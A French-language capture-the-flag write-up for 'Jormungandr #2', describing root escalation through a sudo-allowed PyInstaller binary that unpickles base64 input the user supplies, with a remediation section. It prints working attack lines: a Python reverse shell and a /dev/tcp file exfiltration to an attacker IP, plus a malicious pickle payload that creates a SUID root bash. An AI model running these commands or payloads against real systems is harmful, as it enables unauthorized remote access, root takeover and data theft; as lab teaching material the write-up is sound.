# Jormungandr #2

- **Catégorie :** reverse engineering / privesc
- **Difficulté :** medium (1460 pts)
- **Cible :** `10.10.0.60` (jormungandr, hostname `midgard`)
- **Objectif :** récupérer le `root.txt` (escalade de privilèges)
- **Pré-requis :** shell `jormungandr` obtenu lors de Jormungandr #1
- **Flag :** `EPI{********}`

> Ironie du challenge : le #1 enseignait à **ne jamais `pickle.loads` des données non
> fiables**. Le #2 exploite exactement cette faute - mais côté **root**.

---

## Résumé de la chaîne d'exploitation

```
Accès initial : jormungandr (shell maison via nc 7432, cf. Jormungandr #1)
  └─> reverse shell stable  →  sudo -l  →  (root) NOPASSWD: /opt/ragnarok/ragnarok
        └─> /opt/ragnarok/ = bundle PyInstaller (onedir, Python 3.5)
              └─> exfil du binaire  →  pyinstxtractor  →  uncompyle6  →  code source
                    └─> le programme fait : base64.b64decode(input) puis pickle.loads(...)
                          └─> pickle.loads sur des données CONTRÔLÉES = RCE, et il tourne EN ROOT
                                └─> pickle malveillant (__reduce__ → os.system) → SUID bash root
                                      └─> /tmp/rootbash -p  →  root  →  flag (nom piégé avec espaces)  🏁
```

---

## Techniques utilisées

- Énumération des privilèges sudo (`sudo -l`) → binaire maison en `NOPASSWD root`
- Reconnaissance d'un bundle **PyInstaller** (mode *onedir* : `.so`, `base_library.zip`, `libpython3.5m`)
- Exfiltration de fichier via `/dev/tcp` (bash) sans binaire `nc` sur la cible
- Extraction PyInstaller (`pyinstxtractor`) + **décompilation de `.pyc` Python 3.5** (`uncompyle6`)
- Exploitation d'une **désérialisation pickle non fiable** (`pickle.loads`) → RCE
- Forge d'un **pickle malveillant** via `__reduce__` → `os.system` (protocol 2 pour compat. Py 3.5)
- Escalade root par **bash SUID** (`cp /bin/bash` + `chmod 4755` + `bash -p`)
- Contournement d'un **nom de fichier piégé** (espaces) via glob

## Outils utilisés

`sudo`, `python3`, `pyinstxtractor`, `uncompyle6` (via `pipx`/Docker), `base64`, `pickle`, `bash` (`/dev/tcp`), `nc`

---

## 1. Reverse shell stable & énumération

Depuis le shell maison `mjollnir` (port 7432) du #1, chaque commande tourne dans un
`subprocess` séparé (pas de `cd` persistant). On passe à un vrai TTY via reverse shell :

```bash
# Sur l'attaquant :
nc -lvnp 4444
# Dans le prompt mjollnir (TON_IP = IP attaquant) :
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("TON_IP",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/bash","-i"])'
# Puis stabilisation :
python3 -c 'import pty;pty.spawn("/bin/bash")'   # Ctrl+Z → stty raw -echo; fg
```

Énumération des droits sudo :

```bash
sudo -l
```

```
User jormungandr may run the following commands on midgard:
    (root) NOPASSWD: /opt/ragnarok/ragnarok
```

**Analyse :** on peut lancer un **binaire maison `/opt/ragnarok/ragnarok` en root sans mot
de passe**. Ce n'est pas un GTFOBins → il faut le reverser.

---

## 2. Reconnaissance du binaire `ragnarok`

```bash
ls -la /opt/ragnarok/
```

Le dossier contient `libpython3.5m.so.1.0`, `base_library.zip`, de nombreux
`*.cpython-35m-x86_64-linux-gnu.so` et l'exécutable `ragnarok` (1218080 o).
→ **bundle PyInstaller (mode onedir), Python 3.5**.

Comportement à l'exécution :

```
This is the end of time! Choose your last meal before battle!

meal: burger
Error: the meal is 64 times worst than I thought
```

Tous les mots donnent la même erreur *"64 times worst"* → indice : **ba(se)64**.

---

## 3. Exfiltration + extraction + décompilation

**Exfil** (pas de `nc` sur la cible → on utilise `/dev/tcp` de bash) :

```bash
# Attaquant :
nc -lvnp 5555 > ragnarok
# Cible :
cat /opt/ragnarok/ragnarok > /dev/tcp/TON_IP/5555
```

**Extraction du bundle PyInstaller :**

```bash
python3 pyinstxtractor.py ragnarok      # → ragnarok_extracted/
```

**Décompilation du `.pyc` (Python 3.5).** `uncompyle6` ne tourne pas sous un Python
récent (Kali = 3.14) → on l'isole avec `pipx` (ou un conteneur `python:3.8`) :

```bash
pipx run uncompyle6 ~/ragnarok_extracted/ragnarok.pyc
```

Source obtenu :

```python
from sys import exit
import pickle, base64, binascii
print("This is the end of time! Choose your last meal before battle!\n")
entered = input("meal: ")
try:
    data = base64.b64decode(entered)
except (binascii.Error, EOFError):
    print("Error: the meal is 64 times worst than I thought")   # base64 invalide
    exit()
try:
    meal = pickle.loads(data)                                    # ← RCE !
except (pickle.UnpicklingError, KeyError, EOFError):
    print("Error: If this is your last meal, include at least a pickle in it!")
    exit()
print("Your meal is:", meal)
```

---

## 4. La faille : `pickle.loads` sur une entrée contrôlée, en root

Le programme **décode notre base64** puis **désérialise le pickle** - sur des données
que **nous** fournissons. `pickle.loads` d'un pickle malveillant = **exécution de code
arbitraire**. Comme le binaire tourne en **root** (sudo), notre code s'exécute en root.

On forge un objet dont `__reduce__` renvoie `(os.system, ("commande",))`. Détail
crucial : `ragnarok` est en **Python 3.5** → il faut sérialiser en **`protocol=2`**
(un Python récent produit du protocol 5 illisible par 3.5).

```bash
PAYLOAD=$(python3 -c 'import pickle,os,base64
class E:
 def __reduce__(self): return (os.system,("cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash",))
print(base64.b64encode(pickle.dumps(E(),protocol=2)).decode())')

echo "$PAYLOAD" | sudo /opt/ragnarok/ragnarok
```

> Le code malveillant est **encodé (dormant) dans la chaîne base64** ; il ne se
> « réveille » qu'au `pickle.loads` côté root. base64 sert seulement d'emballage
> anti-casse pour transporter du binaire dans le terminal (ragnarok le `b64decode`
> de l'autre côté). Le `.decode()` final du `print` est juste un `bytes→str`
> d'affichage, sans rapport avec la base64.

---

## 5. Escalade root & flag

Le pickle a créé un **bash SUID root** :

```bash
/tmp/rootbash -p
```

```
# id
uid=1001(jormungandr) gid=1001(jormungandr) euid=0(root) groups=1001(jormungandr)
```

Le flag est dans `/root` mais sous un **nom piégé contenant des espaces**
(`  root.txt `) → les `cat root.txt` échouent. On passe par un **glob** :

```bash
ls -b /root                    # révèle les espaces échappés
cat /root/*root.txt*
```

```
EPI{********}
```

> `den har gudarna era gar mot sitt slut` ≈ « le crépuscule des dieux touche à sa
> fin » (thème Ragnarök).

🏁 **Challenge validé (root).**

> Nettoyage recommandé : `rm /tmp/rootbash`.

---

## Remédiations (bonnes pratiques défensives)

- **Ne JAMAIS `pickle.loads` des données non fiables** : c'est une primitive d'exécution
  de code, pas un simple format de données. Utiliser un format sans exécution (JSON) ou
  une sérialisation authentifiée/signée. (C'est la leçon même du #1, ignorée côté serveur.)
- **N'accorder aucun binaire maison en `sudo NOPASSWD`** sans audit : ici il donne un RCE
  root trivial. Appliquer le moindre privilège ; un binaire lancé en root ne doit jamais
  désérialiser d'entrée utilisateur.
- **L'obfuscation n'est pas de la sécurité** : empaqueter en PyInstaller ralentit à peine
  l'analyse - `pyinstxtractor` + `uncompyle6` restituent le source en quelques secondes.
- **Durcir les binaires SUID/sudo** : surveiller la création de binaires SUID inattendus
  (`/tmp/rootbash`) via auditd/AIDE.
- **Validation d'entrée stricte** : ne pas exécuter/désérialiser ; valider par liste
  blanche des valeurs attendues.
